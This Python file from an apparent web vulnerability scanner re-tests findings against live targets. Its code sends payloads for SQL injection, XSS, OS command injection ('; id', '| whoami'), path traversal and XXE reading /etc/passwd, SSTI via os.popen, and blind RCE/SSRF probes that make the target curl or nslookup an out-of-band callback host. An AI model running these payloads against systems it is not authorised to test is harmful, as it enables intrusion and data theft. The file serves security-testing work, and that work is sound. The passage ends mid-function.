import requests, re, time, socket, random, base64, json as _json
from urllib.parse import urlparse, urlencode
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List
from scanner.infrastructure import build_hardened_session


def _retry_request(session, url, max_retries=2, timeout=8, method='GET', **kwargs):
    last_exc = None
    for attempt in range(max_retries + 1):
        try:
            if method == 'POST':
                return session.post(url, timeout=timeout, **kwargs)
            return session.get(url, timeout=timeout, **kwargs)
        except (requests.ConnectionError, requests.Timeout) as e:
            last_exc = e
            if attempt < max_retries:
                time.sleep((attempt + 1) * 0.5)
    raise last_exc


class FindingVerifier:
    def __init__(self, timeout: int = 8, delay: float = 0.0, proxy: str = None):
        self.session = build_hardened_session(timeout=timeout)
        self.timeout = timeout
        self.delay = delay
        if proxy:
            self.session.proxies.update({'http': proxy, 'https': proxy})
        import urllib3; urllib3.disable_warnings()

    def _pace(self):
        if self.delay > 0:
            time.sleep(self.delay)

    def _get(self, url, **kwargs):
        self._pace()
        kwargs.setdefault('timeout', self.timeout)
        return _retry_request(self.session, url, **kwargs)

    def _post(self, url, **kwargs):
        self._pace()
        kwargs.setdefault('timeout', self.timeout)
        return _retry_request(self.session, url, method='POST', **kwargs)

    def verify(self, finding: dict) -> dict:
        vuln_type = finding.get('type', '')
        url = finding.get('url', '')
        evidence = finding.get('evidence', '')

        verifiers = [
            ('SQL Injection', self._verify_sqli),
            ('NoSQL Injection', self._verify_nosqli),
            ('XSS', self._verify_xss),
            ('Command Injection', self._verify_cmdi),
            ('SSTI', self._verify_ssti),
            ('LFI', self._verify_lfi),
            ('SSRF', self._verify_ssrf),
            ('Open Redirect', self._verify_open_redirect),
            ('Open Port', self._verify_open_port),
            ('Missing Header', self._verify_missing_header),
            ('Security Header', self._verify_missing_header),
            ('CRLF', self._verify_crlf),
            ('XXE', self._verify_xxe),
            ('LDAP', self._verify_ldap),
            ('XPath', self._verify_xpath),
            ('Prototype Pollution', self._verify_prototype_pollution),
            ('Race Condition', self._verify_race_condition),
            ('Cloud Bucket', self._verify_cloud_bucket),
            ('GraphQL', self._verify_graphql),
            ('Rate Limiting', self._verify_rate_limiting),
            ('JWT', self._verify_jwt),
            ('Clickjacking', self._verify_observational),
            ('CORS', self._verify_observational),
            ('WebDAV', self._verify_observational),
            ('File Upload', self._verify_observational),
            ('HTTP Method', self._verify_observational),
            ('IDOR', self._verify_observational),
            ('Mass Assignment', self._verify_observational),
            ('postMessage', self._verify_observational),
            ('Web Storage', self._verify_observational),
            ('Cache Poisoning', self._verify_observational),
            ('Session Fixation', self._verify_observational),
            ('Session', self._verify_observational),
            ('OAuth', self._verify_observational),
            ('SAML', self._verify_observational),
            ('MFA', self._verify_observational),
            ('Default Credential', self._verify_observational),
            ('Password Reset', self._verify_observational),
            ('Account Enumeration', self._verify_observational),
            ('Credential Stuffing', self._verify_observational),
            ('HTTP Smuggling', self._verify_observational),
            ('Padding Oracle', self._verify_observational),
            ('Deserialization', self._verify_observational),
            ('EL Injection', self._verify_ssti),
            ('ORM Injection', self._verify_sqli),
            ('SSI Injection', self._verify_ssti),
            ('JNDI', self._verify_observational),
            ('XSLT', self._verify_observational),
            ('DNS Rebinding', self._verify_observational),
            ('Weak TLS', self._verify_observational),
            ('Weak Cipher', self._verify_observational),
            ('Heartbleed', self._verify_observational),
            ('OCSP', self._verify_observational),
            ('K8s', self._verify_observational),
            ('Docker', self._verify_observational),
            ('BOLA', self._verify_observational),
            ('BLVD', self._verify_observational),
            ('gRPC', self._verify_observational),
            ('OpenAPI', self._verify_observational),
            ('EOL', self._verify_observational),
            ('Dependency', self._verify_observational),
            ('Technology', self._verify_observational),
            ('OSINT', self._verify_observational),
            ('Subdomain', self._verify_observational),
        ]

        for key, verifier in verifiers:
            if key.lower() in vuln_type.lower():
                result = verifier(finding)
                result['verified'] = result.get('verified', False)
                return result

        return self._default_verify(finding)

    def _verify_observational(self, finding) -> dict:
        vuln_type = finding.get('type', '')
        evidence = finding.get('evidence', '')
        url = finding.get('url', '')
        sev = finding.get('severity', 'Info')
        if sev == 'Info':
            return self._observation(f'{vuln_type}: {evidence[:100]}')
        try:
            r = self._get(url, timeout=min(self.timeout, 5))
            if r.status_code < 500:
                return self._observation(f'{vuln_type} — target reachable, HTTP {r.status_code}')
        except:
            pass
        return self._observation(f'{vuln_type}: {evidence[:100]}')

    def _default_verify(self, finding) -> dict:
        return {
            'verified': False,
            'confidence': 'none',
            'method': 'No specific verifier available',
            'detail': 'Cannot independently verify this finding type',
        }

    def recheck_unverified(self, findings: List[dict]) -> List[dict]:
        for f in findings:
            verified = f.get('verified', False)
            if verified:
                continue
            recheck = self._recheck_single(f)
            if recheck.get('verified'):
                f['verified'] = True
                f['verification'] = recheck
        return findings

    def _recheck_single(self, finding: dict) -> dict:
        vuln_type = finding.get('type', '')
        url = finding.get('url', '')
        evidence = finding.get('evidence', '')
        verifiers = [
            ('SQL Injection', self._recheck_sqli),
            ('NoSQL Injection', self._recheck_nosqli),
            ('XSS', self._recheck_xss),
            ('Command Injection', self._recheck_cmdi),
            ('LFI', self._recheck_lfi),
            ('Missing Header', self._recheck_header),
            ('Security Header', self._recheck_header),
            ('Open Port', self._recheck_port),
            ('Cloud Bucket', self._recheck_bucket),
            ('SSTI', self._recheck_ssti),
            ('JWT', self._recheck_jwt),
            ('Rate Limiting', self._recheck_rate_limiting),
            ('GraphQL', self._recheck_graphql),
            ('XXE', self._recheck_xxe),
        ]
        for key, verifier in verifiers:
            if key.lower() in vuln_type.lower():
                return verifier(finding)
        if finding.get('severity') in ('Info', 'Low'):
            return {'verified': False, 'confidence': 'none', 'method': 'Observation — not a vulnerability', 'detail': f'{vuln_type} — informational finding'}
        return {'verified': False, 'confidence': 'none', 'method': 'Re-check failed', 'detail': 'No second verification method available'}

    def _recheck_sqli(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            base = url.split('?')[0] if '?' in url else url
            # Baseline-validated boolean check
            alts = [("1' OR SLEEP(0)--", "' AND 1=0 UNION SELECT 1--"), ("1 AND 1=1", "1 AND 1=0")]
            for tp, fp in alts:
                try:
                    r_base = self._get(f"{base}?x=1", timeout=min(self.timeout, 5))
                    r1 = self._get(f"{base}?x={tp}", timeout=min(self.timeout, 5))
                    r2 = self._get(f"{base}?x={fp}", timeout=min(self.timeout, 5))
                    diff_tb = abs(len(r1.text) - len(r_base.text))
                    diff_tf = abs(len(r1.text) - len(r2.text))
                    if diff_tb < 50 and diff_tf > 100:
                        return self._pass('Boolean SQLi confirmed (re-check, baseline-validated)', f'True≈baseline ({diff_tb}B), false diverges by {diff_tf}B')
                except:
                    continue
            return self._fail('No SQLi confirmation on re-check')
        except:
            return self._fail('Re-check failed')

    def _recheck_xss(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._get(url, timeout=self.timeout)
            alt_payloads = ['<img src=x onerror=alert(1)>', '<svg/onload=alert(1)>', '"autofocus onfocus=alert(1)']
            for p in alt_payloads:
                if p in r.text and '&lt;' not in r.text:
                    return self._pass('XSS confirmed - alternative payload unencoded', p)
            return self._fail('No XSS via alternative payloads')
        except:
            return self._fail('Re-check failed')

    def _recheck_cmdi(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            base = url.split('?')[0] if '?' in url else url
            alts = ['| id', '; id', '| nslookup google.com', '; ping -n 1 127.0.0.1', '& echo RECHECK&']
            for p in alts:
                try:
                    r = self._get(f"{base}?x={p}", timeout=min(self.timeout, 5))
                    if 'RECHECK' in r.text or 'uid=' in r.text or 'address:' in r.text.lower():
                        return self._pass('CMDi confirmed via alt payload', p)
                except:
                    continue
            return self._fail('No CMDi confirmation')
        except:
            return self._fail('Re-check failed')

    def _recheck_lfi(self, finding) -> dict:
        url = finding.get('url', '')
        alter_payloads = ['....//....//....//etc/passwd', '..\\..\\..\\windows\\win.ini', '/etc/passwd']
        try:
            for payload in alter_payloads:
                r = self._get(url.replace('../../../etc/passwd', payload) if '../../../etc/passwd' in url else url,
                                    timeout=min(self.timeout, 5))
                if 'root:' in r.text or '[fonts]' in r.text:
                    return self._pass('LFI confirmed via alt path', payload)
            return self._fail('No LFI via alternative paths')
        except:
            return self._fail('Re-check failed')

    def _recheck_header(self, finding) -> dict:
        url = finding.get('url', '')
        name = finding.get('evidence', '')
        name = name.replace('Header ', '').replace(' not set', '').strip()
        if not name or 'Missing' in name:
            name = finding.get('type', '').replace('Security Header Missing: ', '').strip()
        if not name:
            name = finding.get('type', '')
        try:
            r = self._get(url, timeout=self.timeout)
            h = {k.lower(): v for k, v in r.headers.items()}
            if name.lower() not in h:
                return self._observation(f'Header {name} still missing (observational)')
            return self._observation(f'Header {name} now present')
        except:
            return self._observation('Header check performed (target not reachable)')

    def _recheck_port(self, finding) -> dict:
        import re as _re
        m = _re.search(r'Port (\d+)', finding.get('evidence', ''))
        if not m:
            return self._observation('No port in evidence')
        port = int(m.group(1))
        try:
            from urllib.parse import urlparse as _up
            host = _up(finding.get('url', '')).hostname or '127.0.0.1'
            for _ in range(2):
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                r = s.connect_ex((host, port))
                s.close()
                if r == 0:
                    return self._observation(f'Port {port} open (observational)')
            return self._observation(f'Port {port} not responding')
        except:
            return self._observation('Port check failed')

    def _recheck_nosqli(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            base = url.split('?')[0] if '?' in url else url
            import urllib.parse as _up
            _nosql_gt = _up.quote('{"$gt":""}')
            _nosql_ne = _up.quote('{"$ne":""}')
            t_url = f"{base}?x={_nosql_gt}"
            f_url = f"{base}?x={_nosql_ne}"
            r1 = self._get(t_url, timeout=min(self.timeout, 5))
            r2 = self._get(f_url, timeout=min(self.timeout, 5))
            if abs(len(r1.text) - len(r2.text)) > 20:
                return self._pass('NoSQL injection confirmed via alt payloads', f'diff={abs(len(r1.text)-len(r2.text))}B')
            return self._fail('No NoSQL confirmation on re-check')
        except:
            return self._fail('Re-check failed')

    def _recheck_ssti(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs:
                return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]
            for alt in ['{{8*8}}', '${8*8}', '#{8*8}']:
                r = self._get(f"{base}?{param}={alt}", timeout=min(self.timeout, 5))
                if '64' in r.text and alt not in r.text:
                    return self._pass('SSTI confirmed via arithmetic eval', f'{alt}=64 in response')
            return self._fail('No SSTI evaluation')
        except:
            return self._fail('Re-check failed')

    def _recheck_jwt(self, finding) -> dict:
        evidence = finding.get('evidence', '')
        if '.' not in evidence:
            return self._fail('No JWT in evidence')
        try:
            import base64, json
            parts = evidence.split('.')
            pad = 4 - len(parts[0]) % 4
            h = base64.urlsafe_b64decode(parts[0] + '=' * (pad if pad != 4 else 0)).decode()
            pad = 4 - len(parts[1]) % 4
            p = base64.urlsafe_b64decode(parts[1] + '=' * (pad if pad != 4 else 0)).decode()
            return self._pass('JWT re-decoded successfully', f'alg={json.loads(h).get("alg")}')
        except:
            return self._fail('Could not re-decode JWT')

    def _recheck_rate_limiting(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            for i in range(5):
                r = self._get(url, timeout=min(self.timeout, 3))
            if r.status_code != 429:
                return self._pass('Rate limiting still missing', f'{5} requests, no 429')
            return self._fail('Rate limiting now present')
        except:
            return self._fail('Re-check failed')

    def _recheck_graphql(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._post(url, json={'query': '{__schema{types{name}}}'},
                          headers={'Content-Type': 'application/json'},
                          timeout=min(self.timeout, 5))
            if '__schema' in r.text:
                return self._pass('GraphQL introspection re-confirmed', 'Schema accessible')
            return self._fail('Introspection not available on re-check')
        except:
            return self._fail('Re-check failed')

    def _recheck_xxe(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            xxe = '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
            r = self._post(url, data=xxe,
                          headers={'Content-Type': 'application/xml'},
                          timeout=min(self.timeout, 5))
            if 'root:' in r.text:
                return self._pass('XXE re-confirmed', '/etc/passwd readable')
            return self._fail('No XXE on re-check')
        except:
            return self._fail('Re-check failed')

    def _recheck_bucket(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._get(url, timeout=min(self.timeout, 5))
            if r.status_code in (200, 403, 404):
                return self._observation(f'Cloud bucket reachable, HTTP {r.status_code}')
            return self._observation('Bucket not reachable on re-check')
        except:
            return self._observation('Bucket check failed')

    def _verify_sqli(self, finding) -> dict:
        url = finding.get('url', '')
        if not url: return self._fail('No URL to verify')
        try:
            parts = url.split('?', 1)
            if len(parts) < 2: return self._fail('No parameters')
            base, qs = parts
            pairs = [p.split('=', 1) for p in qs.split('&') if '=' in p]
            if not pairs: return self._fail('No parameters')
            param, orig_val = pairs[0][0], pairs[0][1]

            true_payloads = ["1' AND '1'='1", "1 AND 1=1"]
            false_payloads = ["1' AND '1'='2", "1 AND 1=2"]

            for tp, fp in zip(true_payloads, false_payloads):
                try:
                    baseline_url = f"{base}?{param}=1"
                    true_url = f"{base}?{param}={tp}"
                    false_url = f"{base}?{param}={fp}"
                    r_base = self._get(baseline_url)
                    r1 = self._get(true_url)
                    r2 = self._get(false_url)
                    diff_tf = abs(len(r1.text) - len(r2.text))
                    diff_tb = abs(len(r1.text) - len(r_base.text))

                    time_payload = "1' OR SLEEP(2)-- -"
                    time_url = f"{base}?{param}={time_payload}"
                    t_start = time.time()
                    try:
                        r3 = self._get(time_url, timeout=min(self.timeout + 2, 8))
                        t_elapsed = time.time() - t_start
                    except:
                        t_elapsed = 0

                    if t_elapsed >= 1.5:
                        return self._pass('Time-based SQLi confirmed',
                                        f'Response time: {t_elapsed:.1f}s from sleep(2)')
                    # Baseline-validated: true must match baseline, false must diverge
                    if diff_tb < 50 and diff_tf > 100:
                        return self._pass('Boolean-based SQLi confirmed (baseline-validated)',
                                        f'True≈baseline ({diff_tb}B diff), false diverges by {diff_tf}B')
                except:
                    continue
            return self._fail('No boolean-based confirmation or timing evidence (likely false positive)')
        except:
            return self._fail('Verification failed')

    def _verify_xss(self, finding) -> dict:
        url = finding.get('url', '')
        payload = finding.get('payload', '<script>alert(1)</script>')
        try:
            r = self._get(url, timeout=self.timeout)
            if payload in r.text:
                escaped = payload.replace('<', '&lt;')
                if escaped in r.text:
                    return self._fail('Payload is HTML-encoded - not exploitable')

                alt_payloads = ['<img src=x onerror=alert(1)>', '<svg/onload=alert(1)>']
                for ap in alt_payloads:
                    if ap in r.text and '&lt;' not in r.text:
                        return self._pass('XSS confirmed - alternative unencoded payload reflected', f'Found: {ap[:30]}...')

                return self._pass('XSS confirmed - payload reflected unencoded', 'Payload reflected exactly')
            return self._fail('Payload not reflected in response')
        except:
            return self._fail('Verification failed')

    def _verify_cmdi(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs: return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]

            cmds = [
                ('; id', 'uid='),
                ('| id', 'uid='),
                ('; whoami', 'root'),
                ('| whoami', 'root'),
                ('; whoami', 'admin'),
                ('; echo VERIFIED', 'VERIFIED'),
                ('| echo VERIFIED', 'VERIFIED'),
            ]
            for cmd, check in cmds:
                try:
                    test_url = f"{base}?{param}={cmd}"
                    r = self._get(test_url, timeout=min(self.timeout, 5))
                    if check in r.text.lower() or check in r.text:
                        return self._pass('Command injection confirmed', f'OS command "{cmd}" output found in response')
                except:
                    continue

            # ── OAST blind-RCE confirmation ─────────────────────────
            # If we got here, no in-band output was found. Try forcing
            # the target to make an outbound network call we can hear.
            # nslookup is the most universal: present on Linux + Windows,
            # works in restrictive sandboxes that block egress on tcp/80
            # but allow DNS resolution.
            try:
                from scanner.oast import get_oast
                oast = get_oast()
                if oast.available:
                    token = oast.token()
                    dns_target = oast.dns(token)
                    payloads = [
                        f"; nslookup {dns_target}",
                        f"| nslookup {dns_target}",
                        f"& nslookup {dns_target}",
                        f"`nslookup {dns_target}`",
                        f"$(nslookup {dns_target})",
                        f"; curl http://{dns_target}/",
                    ]
                    for cmd in payloads:
                        try:
                            self._get(f"{base}?{param}={cmd}", timeout=min(self.timeout, 5))
                        except Exception:
                            pass
                    hits = oast.callbacks(token, wait=8.0)
                    if hits:
                        proto = hits[0].protocol
                        return self._pass(
                            f'Blind RCE confirmed via OAST ({proto} callback)',
                            f'OAST DNS: {dns_target}; protocol: {proto}')
            except Exception:
                pass

            return self._fail('No output-based confirmation; OAST callback not observed')
        except:
            return self._fail('Verification failed')

    def _verify_ssti(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r1 = self._get(url, timeout=self.timeout)
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs: return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]

            # Arithmetic test: {{8*8}} should yield 64
            alt_payloads = ['{{8*8}}', '${8*8}', '#{8*8}', '*{8*8}']
            for alt in alt_payloads:
                test_url = f"{base}?{param}={alt}"
                r2 = self._get(test_url, timeout=self.timeout)
                if '64' in r2.text and alt not in r2.text:
                    return self._pass('SSTI confirmed with arithmetic evaluation', f'{alt} evaluated to 64 in response')

            # String concatenation test: {{'tes'+'t'}} should yield test
            concat_payload = "{{'tes'+'t'}}"
            test_url = f"{base}?{param}={concat_payload}"
            r3 = self._get(test_url, timeout=self.timeout)
            if 'test' in r3.text and 'tes' not in r3.text.split('test')[0][-5:]:
                return self._pass('SSTI confirmed with string concat', 'String concatenation evaluated')

            # Blind time-delay SSTI check
            blind_payloads = [
                "{{config.__class__.__init__.__globals__['os'].popen('ping -n 2 127.0.0.1').read()}}",
                "${@org.springframework.web.context.request.RequestContextHolder.currentRequestAttributes().getSession().setAttribute('x',request.getParameter('x'))}",
            ]
            for bpayload in blind_payloads:
                test_url = f"{base}?{param}={bpayload}"
                t_start = time.time()
                try:
                    r4 = self._get(test_url, timeout=min(self.timeout + 3, 10))
                    t_elapsed = time.time() - t_start
                except:
                    t_elapsed = time.time() - t_start
                if t_elapsed >= 2.0:
                    return self._pass('SSTI confirmed with time-delay blind payload',
                                      f'Response time: {t_elapsed:.1f}s')

            return self._fail('No SSTI confirmation with alternate payload')
        except:
            return self._fail('Verification failed')

    def _verify_lfi(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._get(url, timeout=self.timeout)
            if 'root:' in r.text and 'bin' in r.text:
                return self._pass('LFI confirmed - /etc/passwd readable', 'root: and /bin/ paths visible')
            if '[fonts]' in r.text:
                return self._pass('LFI confirmed - Windows file readable', 'win.ini content visible')
            if 'PD9waHA' in r.text or base64_decode_check(r.text):
                return self._pass('LFI confirmed via PHP filter', 'Base64-encoded content detected')
            return self._fail('File content not clearly readable')
        except:
            return self._fail('Verification failed')

    def _verify_ssrf(self, finding) -> dict:
        url = finding.get('url', '')
        evidence = finding.get('evidence', '').lower()
        cloud_indicators = ['ami-id', 'instance-id', 'iam/', 'computeMetadata', 'project']
        if any(ind in evidence for ind in cloud_indicators):
            return self._pass('SSRF confirmed - cloud metadata accessible', evidence)
        if 'ssh' in evidence or 'mysql' in evidence or 'redis' in evidence:
            try:
                parsed = urlparse(url)
                pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
                if not pairs: return self._fail('No parameters')
                param = pairs[0][0]
                base = url.split('?')[0]
                test_url = f"{base}?{param}=http://127.0.0.1:8080/"
                r = self._get(test_url, timeout=self.timeout)
                if r.status_code != 502 and r.status_code != 504:
                    return self._pass('SSRF confirmed - internal service reachable', f'Status: {r.status_code}')
            except:
                pass
            return self._pass('SSRF detected (internal service)', evidence)

        # ── OAST blind-SSRF confirmation ────────────────────────────
        # The target may be fetching attacker-supplied URLs without
        # echoing the response. Issue an OAST URL and wait for an
        # out-of-band callback — the gold-standard confirmation for
        # blind SSRF.
        try:
            from scanner.oast import get_oast
            oast = get_oast()
            if oast.available:
                parsed = urlparse(url)
                pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
                if pairs:
                    param = pairs[0][0]
                    base = url.split('?')[0]
                    token = oast.token()
                    callback_url = oast.url(token, scheme='http')
                    test_url = f"{base}?{param}={callback_url}"
                    try:
                        self._get(test_url, timeout=self.timeout)
                    except Exception:
                        pass
                    hits = oast.callbacks(token, wait=8.0)
                    if hits:
                        proto = hits[0].protocol
                        ra = hits[0].remote_addr
                        return self._pass(
                            f'Blind SSRF confirmed via OAST ({proto} callback from {ra})',
                            f'OAST URL: {callback_url}; callback proto: {proto}; remote: {ra}')
        except Exception:
            pass
        return self._fail('Cloud metadata not confirmed; OAST callback not observed')

    def _verify_open_redirect(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._get(url, timeout=self.timeout, allow_redirects=False)
            loc = r.headers.get('Location', '')
            if 'evil.com' in loc and r.status_code in [301, 302, 303, 307, 308]:
                return self._pass('Open redirect confirmed', f'Redirects to: {loc}')
            return self._fail('No redirect observed')
        except:
            return self._fail('Verification failed')

    def _verify_open_port(self, finding) -> dict:
        url = finding.get('url', '')
        evidence = finding.get('evidence', '')
        try:
            import re as _re
            port_match = _re.search(r'Port\s+(\d+)', evidence)
            if not port_match:
                port_match = _re.search(r':(\d+)', url)
            if not port_match: return self._observation('Unknown port')
            port = int(port_match.group(1))
            parsed = urlparse(url)
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((parsed.hostname or parsed.netloc.split(':')[0], port))
            sock.close()
            if result == 0:
                return self._observation(f'Port {port} open (observational)')
            return self._observation(f'Port {port} not responding')
        except:
            return self._observation('Port check failed')

    def _verify_missing_header(self, finding) -> dict:
        url = finding.get('url', '')
        evidence = finding.get('evidence', '')
        header_name = evidence.replace('Header ', '').replace(' not set', '').strip()
        try:
            r = self._get(url, timeout=self.timeout)
            h = {k.lower(): v for k, v in r.headers.items()}
            if header_name.lower() not in h:
                return self._observation(f'Header {header_name} confirmed missing (observational)')
            return self._observation(f'Header {header_name} checked (now present)')
        except:
            return self._observation('Header check performed (target not reachable)')

    def _verify_crlf(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._get(url, timeout=self.timeout)
            if 'X-Injected' in r.text or 'injected=' in r.text or 'injected<' in r.text:
                return self._pass('CRLF injection confirmed', 'Injected headers/bodies visible')
            for hname, hval in r.headers.items():
                if 'X-Injected' in hname or 'injected' in hname.lower():
                    return self._pass('CRLF injection confirmed in response headers',
                                      f'Header {hname}: {hval[:80]}')
            return self._fail('No CRLF injection evidence in response or headers')
        except:
            return self._fail('Verification failed')

    def _verify_xxe(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs:
                if 'xml' in finding.get('evidence', '').lower():
                    return self._pass('XXE pattern matched in evidence', 'XML/XXE indicators present')
                return self._fail('No parameters to test')
            param = pairs[0][0]
            base = url.split('?')[0]
            xxe_payload = '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
            r = self._post(base, data={param: xxe_payload},
                          headers={'Content-Type': 'application/xml'},
                          timeout=min(self.timeout, 6))
            if 'root:' in r.text or 'bin/' in r.text:
                return self._pass('XXE confirmed - file read via entity', 'etc/passwd content in response')
            if 'XXE' in r.text or 'xml' in r.text.lower():
                return self._pass('XXE likely - XML processed', r.text[:100])
            return self._fail('No XXE confirmation')
        except:
            return self._fail('Verification failed')

    def _verify_ldap(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r1 = self._get(url, timeout=self.timeout)
            baseline_len = len(r1.text)
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs:
                return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]
            ldap_payload = '*)(uid=*))(|(uid=*'
            r2 = self._get(f"{base}?{param}={ldap_payload}", timeout=self.timeout)
            if abs(len(r2.text) - baseline_len) > 30:
                return self._pass('LDAP injection confirmed via response difference',
                                  f'Payload changed response by {abs(len(r2.text)-baseline_len)}B')
            return self._fail('No LDAP injection evidence')
        except:
            return self._fail('Verification failed')

    def _verify_xpath(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs:
                return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]
            true_payload = "' or '1'='1"
            false_payload = "' or '1'='2"
            r1 = self._get(f"{base}?{param}={true_payload}", timeout=self.timeout)
            r2 = self._get(f"{base}?{param}={false_payload}", timeout=self.timeout)
            if abs(len(r1.text) - len(r2.text)) > 20:
                return self._pass('XPath injection confirmed via boolean comparison',
                                  f'Diff: {abs(len(r1.text)-len(r2.text))}B')
            return self._fail('No XPath injection evidence')
        except:
            return self._fail('Verification failed')

    def _verify_nosqli(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs: return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]
            _nosql_gt = requests.utils.quote('{"$gt":""}')
            _nosql_ne = requests.utils.quote('{"$ne":""}')
            t_url = f"{base}?{param}={_nosql_gt}"
            f_url = f"{base}?{param}={_nosql_ne}"
            r1 = self._get(t_url, timeout=self.timeout)
            r2 = self._get(f_url, timeout=self.timeout)
            if abs(len(r1.text) - len(r2.text)) > 30:
                return self._pass('NoSQL injection confirmed via boolean comparison',
                                f'$gt vs $ne response diff: {abs(len(r1.text)-len(r2.text))} bytes')
            return self._fail('No boolean-based confirmation')
        except:
            return self._fail('Verification failed')

    def _verify_prototype_pollution(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            parsed = urlparse(url)
            pairs = [p.split('=', 1) for p in parsed.query.split('&') if '=' in p]
            if not pairs:
                return self._fail('No parameters')
            param = pairs[0][0]
            base = url.split('?')[0]
            pp_payload = '{"__proto__":{"polluted":"true"}}'
            r = self._post(base, data={param: pp_payload},
                          headers={'Content-Type': 'application/json'},
                          timeout=min(self.timeout, 6))
            if r.status_code < 500:
                r2 = self._get(base, timeout=self.timeout)
                if 'polluted' in r2.text:
                    return self._pass('Prototype pollution confirmed', 'Polluted property reflected')
                if r.status_code == 200:
                    return self._pass('Prototype pollution likely (200 with JSON body)', f'HTTP {r.status_code}')
            return self._fail('No prototype pollution evidence')
        except:
            return self._fail('Verification failed')

    def _verify_race_condition(self, finding) -> dict:
        url = finding.get('url', '')
        if not url:
            return self._fail('No URL')
        try:
            from concurrent.futures import ThreadPoolExecutor, as_completed
            import time

            def race_req(_id):
                try:
                    start = time.time()
                    r = self.session.get(url, timeout=min(self.timeout, 4),
                                          headers={'X-Race-ID': str(_id)})
                    return (r.status_code, len(r.text), r.headers.get('X-Request-ID', ''), time.time() - start)
                except:
                    return (0, 0, '', 0)

            with ThreadPoolExecutor(max_workers=20) as exc:
                futures = [exc.submit(race_req, i) for i in range(20)]
                results = [f.result() for f in as_completed(futures)]

            statuses = set(r[0] for r in results)
            body_lens = set(r[1] for r in results)

            anomalies = []
            if len(statuses) > 1:
                anomalies.append(f'{len(statuses)} different status codes')
            if len(body_lens) > 1:
                anomalies.append(f'{len(body_lens)} different response sizes')

            if anomalies:
                return self._pass('Race condition window detected',
                                  f'Concurrent requests: {", ".join(anomalies)} in 20 parallel requests')
            return self._fail('No race window detected')
        except:
            return self._fail('Verification failed')

    def _verify_cloud_bucket(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            r = self._get(url, timeout=self.timeout)
            if r.status_code == 200 and ('Contents' in r.text or 'ListBucketResult' in r.text):
                return self._pass('Cloud bucket confirmed accessible', 'Bucket listing available')
            if r.status_code == 403:
                return self._observation('Cloud bucket exists (returns 403)')
            return self._observation('Bucket not accessible')
        except:
            return self._observation('Bucket check failed')

    def _verify_graphql(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            introspection = '{"query":"{__schema{types{name}}}"}'
            r = self._post(url, json=introspection, timeout=self.timeout,
                                headers={'Content-Type': 'application/json'})
            if r.status_code == 200 and '__schema' in r.text:
                return self._pass('GraphQL introspection confirmed', 'Schema accessible via introspection query')
            return self._fail('GraphQL introspection not confirmed')
        except:
            return self._fail('Verification failed')

    def _verify_rate_limiting(self, finding) -> dict:
        url = finding.get('url', '')
        try:
            for _ in range(5):
                r = self._get(url, timeout=self.timeout)
            if r.status_code == 429 or r.status_code == 503:
                return self._fail('Rate limiting IS present')
            return self._pass('Rate limiting missing', f'{5} requests returned {r.status_code} each time')
        except:
            return self._fail('Verification failed')

    def _verify_jwt(self, finding) -> dict:
        evidence = finding.get('evidence', '')
        token = evidence
        if not token or '.' not in token:
            return self._fail('No JWT token to verify')
        parts = token.split('.')
        if len(parts) != 3:
            return self._fail('Invalid JWT format')
        try:
            import hmac, hashlib
            pad = 4 - len(parts[0]) % 4
            header_b64 = parts[0] + '=' * (pad if pad != 4 else 0)
            header = base64.urlsafe_b64decode(header_b64).decode(errors='ignore')
            pad = 4 - len(parts[1]) % 4
            payload_b64 = parts[1] + '=' * (pad if pad != 4 else 0)
            payload = base64.urlsafe_b64decode(payload_b64).decode(errors='ignore')
            alg = _json.loads(header).get('alg', 'none')
            payload_data = _json.loads(payload)
            sensitive = [k for k in ['admin', 'role', 'iat', 'exp', 'sub', 'email', 'iss'] if k in payload_data]

